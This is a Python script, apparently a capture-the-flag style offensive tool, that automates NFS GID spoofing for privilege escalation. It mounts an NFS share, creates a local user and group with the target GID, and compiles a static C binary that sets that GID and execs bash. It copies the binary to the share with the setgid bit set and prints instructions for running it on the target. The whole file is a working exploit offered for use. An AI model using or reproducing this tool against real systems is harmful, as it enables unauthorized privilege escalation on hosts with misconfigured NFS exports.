#!/usr/bin/env python3
"""
NFS GID Spoofing Privilege Escalation Tool
Automates the creation of setgid binaries via NFS shares
"""

import os
import sys
import subprocess
import argparse
import tempfile
import random
from pathlib import Path

class Colors:
    BLUE = '\033[94m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    END = '\033[0m'
    BOLD = '\033[1m'

def print_info(msg): print(f"{Colors.BLUE}[*]{Colors.END} {msg}")
def print_success(msg): print(f"{Colors.GREEN}[+]{Colors.END} {msg}")
def print_warning(msg): print(f"{Colors.YELLOW}[!]{Colors.END} {msg}")
def print_error(msg): print(f"{Colors.RED}[-]{Colors.END} {msg}")

class NFSGIDSpoofer:
    def __init__(self, nfs_share, target_gid, mount_point=None):
        self.nfs_share = nfs_share
        self.target_gid = target_gid
        self.mount_point = mount_point or f"/tmp/nfs_mount_{target_gid}"
        self.fake_user = f"nfs_user_{target_gid}"
        self.fake_group = f"nfs_group_{target_gid}"
        self.cleanup_needed = False
        # track whether we created accounts so cleanup is safe
        self.created_user = False
        self.created_group = False
        
    def check_root(self):
        """Check if running as root"""
        if os.geteuid() != 0:
            print_error("This script must be run as root!")
            sys.exit(1)
    
    # UID allocation removed to keep the script simple; system-assigned UIDs are used.
    
    def user_exists(self, username):
        """Check if user exists"""
        result = subprocess.run(
            ["id", username],
            capture_output=True, text=True
        )
        return result.returncode == 0
    
    def group_exists(self, groupname):
        """Check if group exists"""
        result = subprocess.run(
            ["getent", "group", groupname],
            capture_output=True, text=True
        )
        return result.returncode == 0
    
    def mount_nfs(self):
        """Mount the NFS share"""
        # Check if already mounted
        with open('/proc/mounts', 'r') as f:
            if self.mount_point in f.read():
                print_warning(f"{self.mount_point} is already mounted")
                # Still mark for cleanup so we unmount after the script finishes
                self.cleanup_needed = True
                return True
        
        print_info(f"Creating mount point: {self.mount_point}")
        Path(self.mount_point).mkdir(parents=True, exist_ok=True)
        
        print_info(f"Mounting NFS share: {self.nfs_share}")
        result = subprocess.run(
            ["mount", "-t", "nfs", self.nfs_share, self.mount_point],
            capture_output=True, text=True
        )
        
        if result.returncode != 0:
            print_error(f"Failed to mount NFS share: {result.stderr}")
            return False
        
        print_success(f"Successfully mounted {self.nfs_share} to {self.mount_point}")
        self.cleanup_needed = True
        return True
    
    def create_fake_user(self):
        """Create a user with target GID as primary group"""
        # Check if group with target GID already exists
        group_check = subprocess.run(
            ["getent", "group", str(self.target_gid)],
            capture_output=True, text=True
        )
        
        if group_check.returncode == 0:
            print_warning(f"Group with GID {self.target_gid} already exists")
            existing_group = group_check.stdout.split(':')[0]
            self.fake_group = existing_group
        else:
            # Create new group
            print_info(f"Creating group '{self.fake_group}' with GID {self.target_gid}")
            result = subprocess.run(
                ["groupadd", "-g", str(self.target_gid), self.fake_group],
                capture_output=True, text=True
            )
            
            if result.returncode != 0:
                print_error(f"Failed to create group: {result.stderr}")
                return False
            
            print_success(f"Group '{self.fake_group}' created")
            self.created_group = True
        
        # Check if user already exists
        if self.user_exists(self.fake_user):
            print_warning(f"User '{self.fake_user}' already exists, using it")
            return True
        
        # Create user without specifying UID; let the system pick a free UID.
        print_info(f"Creating user '{self.fake_user}' with primary GID {self.target_gid}")
        result = subprocess.run(
            ["useradd", "-g", str(self.target_gid), self.fake_user],
            capture_output=True, text=True
        )

        if result.returncode != 0:
            # If user already exists, treat as success but mark as not created
            if "already exists" in (result.stderr or "").lower():
                print_warning(f"User '{self.fake_user}' already exists, using it")
                self.created_user = False
                return True

            print_error(f"Failed to create user: {result.stderr}")
            return False

        print_success(f"User '{self.fake_user}' created successfully")
        self.created_user = True
        return True
    
    def compile_setgid_binary(self):
        """Compile a static setgid binary"""
        print_info("Creating setgid binary source code")
        
        c_code = f"""
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {{
    setresgid({self.target_gid}, {self.target_gid}, {self.target_gid});
    execl("/bin/bash", "bash", NULL);
    return 0;
}}
"""
        
        with tempfile.NamedTemporaryFile(mode='w', suffix='.c', delete=False) as f:
            f.write(c_code)
            source_file = f.name
        
        print_info("Compiling static binary")
        fd, binary_file = tempfile.mkstemp(suffix='_shell')
        os.close(fd)
        
        result = subprocess.run(
            ["gcc", source_file, "-o", binary_file, "-static"],
            capture_output=True, text=True
        )
        
        os.unlink(source_file)

        if result.returncode != 0:
            print_error(f"Compilation failed: {result.stderr}")
            try:
                os.unlink(binary_file)
            except Exception:
                pass
            return None

        # Make the temp binary readable/executable so another user can copy it
        try:
            os.chmod(binary_file, 0o755)
        except Exception:
            pass

        print_success("Binary compiled successfully")
        return binary_file
    
    def deploy_binary(self, binary_path, nfs_target_dir):
        """Deploy the binary to NFS with correct ownership"""
        target_path = Path(self.mount_point) / nfs_target_dir.lstrip('/')
        
        if not target_path.exists():
            print_error(f"Target directory does not exist: {target_path}")
            return False
        
        # Check if directory is writable
        if not os.access(target_path, os.W_OK):
            # Try as fake user
            test_result = subprocess.run(
                ["sudo", "-u", self.fake_user, "test", "-w", str(target_path)],
                capture_output=True
            )
            if test_result.returncode != 0:
                print_error(f"Target directory is not writable: {target_path}")
                return False
        
        binary_name = f"escalate_{self.target_gid}"
        final_path = target_path / binary_name
        
        print_info(f"Copying binary to {final_path}")
        result = subprocess.run(
            ["sudo", "-u", self.fake_user, "cp", binary_path, str(final_path)],
            capture_output=True, text=True
        )
        
        if result.returncode != 0:
            print_error(f"Failed to copy binary: {result.stderr}")
            return False
        
        print_info("Setting setgid bit (2755)")
        result = subprocess.run(
            ["sudo", "-u", self.fake_user, "chmod", "2755", str(final_path)],
            capture_output=True, text=True
        )
        
        if result.returncode != 0:
            print_error(f"Failed to set permissions: {result.stderr}")
            return False
        
        # Verify
        stat_result = subprocess.run(
            ["ls", "-la", str(final_path)],
            capture_output=True, text=True
        )
        
        if 's' not in stat_result.stdout.lower():
            print_warning("Setgid bit may not be set correctly")
        
        print_success("Binary deployed successfully!")
        print_info(f"Permissions: {stat_result.stdout.strip()}")
        print(f"\n{Colors.GREEN}[+]{Colors.END} On target system, execute: {Colors.BOLD}{nfs_target_dir}/{binary_name} -p{Colors.END}")
        
        return True
    
    def cleanup(self):
        """Cleanup resources"""
        print_info("Cleaning up...")

        # If we created the mountpoint and mounted it, unmount and remove it.
        if self.cleanup_needed:
            # Unmount
            subprocess.run(["umount", self.mount_point], capture_output=True)

            # Remove mount point
            if os.path.exists(self.mount_point):
                try:
                    os.rmdir(self.mount_point)
                except Exception:
                    pass

        # Delete user only if this script created it
        if self.created_user and self.user_exists(self.fake_user):
            subprocess.run(["userdel", "-f", self.fake_user], capture_output=True)

        # Delete group only if this script created it and name matches convention
        if self.created_group and self.fake_group.startswith("nfs_group_") and self.group_exists(self.fake_group):
            subprocess.run(["groupdel", self.fake_group], capture_output=True)

        print_success("Cleanup complete")
        # reset flag
        self.cleanup_needed = False
    
    def exploit(self, target_dir):
        """Run the full exploitation chain"""
        try:
            self.check_root()
            
            if not self.mount_nfs():
                return False
            
            if not self.create_fake_user():
                self.cleanup()
                return False
            
            binary_path = self.compile_setgid_binary()
            if not binary_path:
                self.cleanup()
                return False
            
            success = self.deploy_binary(binary_path, target_dir)
            
            # Always cleanup temp binary
            if os.path.exists(binary_path):
                os.unlink(binary_path)
            
            if success:
                print("\n" + "="*60)
                print_success("Exploitation successful!")
                print(f"{Colors.GREEN}[+]{Colors.END} Execute on target: {Colors.BOLD}{target_dir}/escalate_{self.target_gid} -p{Colors.END}")
                print(f"{Colors.GREEN}[+]{Colors.END} You will gain GID: {Colors.BOLD}{self.target_gid}{Colors.END}")
                print("="*60)
            
            return success
            
        except KeyboardInterrupt:
            print(f"\n{Colors.RED}[-]{Colors.END} Interrupted by user")
            self.cleanup()
            return False
        except Exception as e:
            print_error(f"Error: {e}")
            import traceback
            traceback.print_exc()
            self.cleanup()
            return False

def main():
    banner = f"""{Colors.BLUE}{Colors.BOLD}
╔═══════════════════════════════════════════════════════════╗
║       NFS GID Spoofing Privilege Escalation Tool          ║
║                     by @itsrez                            ║
╚═══════════════════════════════════════════════════════════╝{Colors.END}
"""
    
    # Ensure we can print Unicode characters even when running under sudo
    try:
        print(banner)
    except UnicodeEncodeError:
        # Fallback to simple ASCII if terminal doesn't support Unicode
        print(f"{Colors.BLUE}{Colors.BOLD}{'=' * 60}{Colors.END}")
        print(f"{Colors.BLUE}{Colors.BOLD}  NFS GID Spoofing Privilege Escalation Tool{Colors.END}")
        print(f"{Colors.BLUE}{Colors.BOLD}  by @itsrez{Colors.END}")
        print(f"{Colors.BLUE}{Colors.BOLD}{'=' * 60}{Colors.END}")
        print()
    
    parser = argparse.ArgumentParser(
        description="NFS GID Spoofing Privilege Escalation Tool",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Basic usage
  sudo python3 nfs_gid_spoof.py -s 192.168.100.2:/srv/web.fries.htb -g 59605603 -d /shared
  
  # With custom mount point
  sudo python3 nfs_gid_spoof.py -s 10.10.10.10:/export -g 1000 -d /tmp -m /mnt/custom
  
  # Keep environment after exploitation
  sudo python3 nfs_gid_spoof.py -s 192.168.100.2:/srv/web -g 1000 -d /shared --no-cleanup
        """
    )
    
    parser.add_argument("-s", "--share", required=True,
                        help="NFS share (e.g., 192.168.1.10:/export)")
    parser.add_argument("-g", "--gid", required=True, type=int,
                        help="Target GID to spoof")
    parser.add_argument("-d", "--directory", required=True,
                        help="Target directory on NFS (e.g., /shared)")
    parser.add_argument("-m", "--mount", 
                        help="Custom mount point (default: /tmp/nfs_mount_<GID>)")
    parser.add_argument("--no-cleanup", action="store_true",
                        help="Don't cleanup after exploitation")
    
    args = parser.parse_args()
    
    spoofer = NFSGIDSpoofer(args.share, args.gid, args.mount)
    success = spoofer.exploit(args.directory)
    
    if not args.no_cleanup:
        spoofer.cleanup()
    else:
        print(f"\n{Colors.YELLOW}[!]{Colors.END} Cleanup skipped. To cleanup manually:")
        print(f"    sudo umount {spoofer.mount_point}")
        print(f"    sudo userdel -f {spoofer.fake_user}")
        print(f"    sudo groupdel {spoofer.fake_group}")
    
    sys.exit(0 if success else 1)

if __name__ == "__main__":
    main()
